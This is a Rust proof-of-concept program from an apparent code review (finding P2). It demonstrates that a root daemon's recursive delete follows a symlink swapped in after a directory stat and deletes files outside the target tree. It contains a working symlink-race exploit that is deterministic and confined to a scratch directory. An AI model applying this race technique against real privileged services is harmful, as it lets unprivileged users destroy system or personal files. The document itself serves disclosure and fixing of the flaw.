//! P2 — recursive delete through the root backend follows a swapped-in
//! symlink and deletes files OUTSIDE the tree.
//!
//! `RootBackend` does not override `Backend::remove_tree`, so the engine's
//! Delete job (engine.rs:1466, :1775) runs the trait's path-walking default
//! (fs-backend/src/traits.rs:460-530): stat(nofollow) -> list(path) ->
//! stat/remove(path/child).  Every call re-resolves the whole path in the
//! daemon, as uid 0.  The local backend overrides remove_tree with dirfds +
//! O_NOFOLLOW + (dev, ino) checks and has a regression test for exactly this
//! swap (fs-local/src/tests.rs:830 remove_tree_race_swaps_a_child_for_a_symlink).
//!
//! The wrapper below delegates every call to a real `RootBackend` (real daemon)
//! and only performs the attacker's swap right after the walk stat-ed
//! `victim` as a directory — the race window, made deterministic.  It does NOT
//! override remove_tree, so the walk that runs is the same default code the
//! engine gets for a root location.
use std::fs;
use std::ops::ControlFlow;
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};

use fs_backend::*;
use fs_root::RootBackend;
use fs_types::{BPath, Caps, FsError, Stat};
use review11_proofs::{bp, fresh, sibling};

struct Swap {
    inner: RootBackend,
    victim: BPath,
    victim_fs: PathBuf,
    outside: PathBuf,
    fired: AtomicBool,
}

impl Backend for Swap {
    fn caps(&self, at: &BPath) -> Caps {
        self.inner.caps(at)
    }
    fn stat(&self, p: &BPath, follow: bool, cx: &OpCtx<'_>) -> Result<Stat, FsError> {
        let r = self.inner.stat(p, follow, cx);
        if p == &self.victim && !self.fired.swap(true, Ordering::SeqCst) {
            // attacker (anyone who can write the PARENT of victim)
            fs::rename(&self.victim_fs, self.victim_fs.with_extension("moved")).unwrap();
            std::os::unix::fs::symlink(&self.outside, &self.victim_fs).unwrap();
            eprintln!("  [race] {} swapped for a symlink to {}", self.victim_fs.display(), self.outside.display());
        }
        r
    }
    fn list(&self, d: &BPath, cx: &OpCtx<'_>, s: &mut dyn FnMut(DirEntry) -> ControlFlow<()>) -> Result<(), FsError> {
        self.inner.list(d, cx, s)
    }
    fn read_link(&self, p: &BPath, cx: &OpCtx<'_>) -> Result<Vec<u8>, FsError> {
        self.inner.read_link(p, cx)
    }
    fn open_read(&self, p: &BPath, cx: &OpCtx<'_>) -> Result<Box<dyn ReadHandle>, FsError> {
        self.inner.open_read(p, cx)
    }
    fn open_write(&self, p: &BPath, o: WriteOpts, cx: &OpCtx<'_>) -> Result<Box<dyn WriteHandle>, FsError> {
        self.inner.open_write(p, o, cx)
    }
    fn mkdir(&self, p: &BPath, m: Option<u32>, cx: &OpCtx<'_>) -> Result<(), FsError> {
        self.inner.mkdir(p, m, cx)
    }
    fn remove(&self, p: &BPath, d: bool, cx: &OpCtx<'_>) -> Result<(), FsError> {
        self.inner.remove(p, d, cx)
    }
    fn rename(&self, a: &BPath, b: &BPath, f: RenameFlags, cx: &OpCtx<'_>) -> Result<(), FsError> {
        self.inner.rename(a, b, f, cx)
    }
    fn set_attrs(&self, p: &BPath, a: &SetAttrs, f: bool, cx: &OpCtx<'_>) -> Result<(), FsError> {
        self.inner.set_attrs(p, a, f, cx)
    }
}

fn ls(p: &PathBuf) -> Vec<String> {
    let mut v: Vec<String> = fs::read_dir(p)
        .map(|r| r.filter_map(|e| e.ok()).map(|e| e.file_name().to_string_lossy().into_owned()).collect())
        .unwrap_or_default();
    v.sort();
    v
}

fn main() {
    let work = PathBuf::from(std::env::args().nth(1).expect("work dir"));
    let dir = fresh(&work, "p2");
    let tree = dir.join("deleteme"); // what the user asked to delete
    let victim = tree.join("cache");
    let outside = dir.join("elsewhere"); // stands for /data/system, /data/media/0/DCIM, ...
    fs::create_dir_all(&victim).unwrap();
    fs::write(victim.join("junk.bin"), b"junk").unwrap();
    fs::create_dir_all(&outside).unwrap();
    for n in ["precious-1.jpg", "precious-2.jpg", "packages.xml"] {
        fs::write(outside.join(n), b"keep me").unwrap();
    }
    println!("P2  delete {} (recursive) through RootBackend", tree.display());
    println!("  outside before: {:?}", ls(&outside));

    let be = Swap {
        inner: RootBackend::direct(sibling("rootd")),
        victim: bp(&victim),
        victim_fs: victim.clone(),
        outside: outside.clone(),
        fired: AtomicBool::new(false),
    };
    let tok = CancelToken::new();
    let cx = OpCtx::new(&tok);
    let mut errors = Vec::new();
    let mut removed = Vec::new();
    let r = be.remove_tree(
        &bp(&tree),
        &cx,
        &mut |p, e| {
            errors.push(format!("{}: {e}", p.display_lossy()));
            TreeErrorAction::Skip
        },
        &mut |p| removed.push(p.display_lossy().to_string()),
    );
    println!("  remove_tree -> {:?}", r);
    println!("  reported removed: {:?}", removed);
    println!("  reported errors:  {:?}", errors);
    let after = ls(&outside);
    println!("  outside after:  {:?}", after);
    if after.len() < 3 {
        println!("RESULT P2: CONFIRMED the root delete followed the swapped symlink and removed {} file(s) outside the tree", 3 - after.len());
    } else {
        println!("RESULT P2: not reproduced");
    }
}
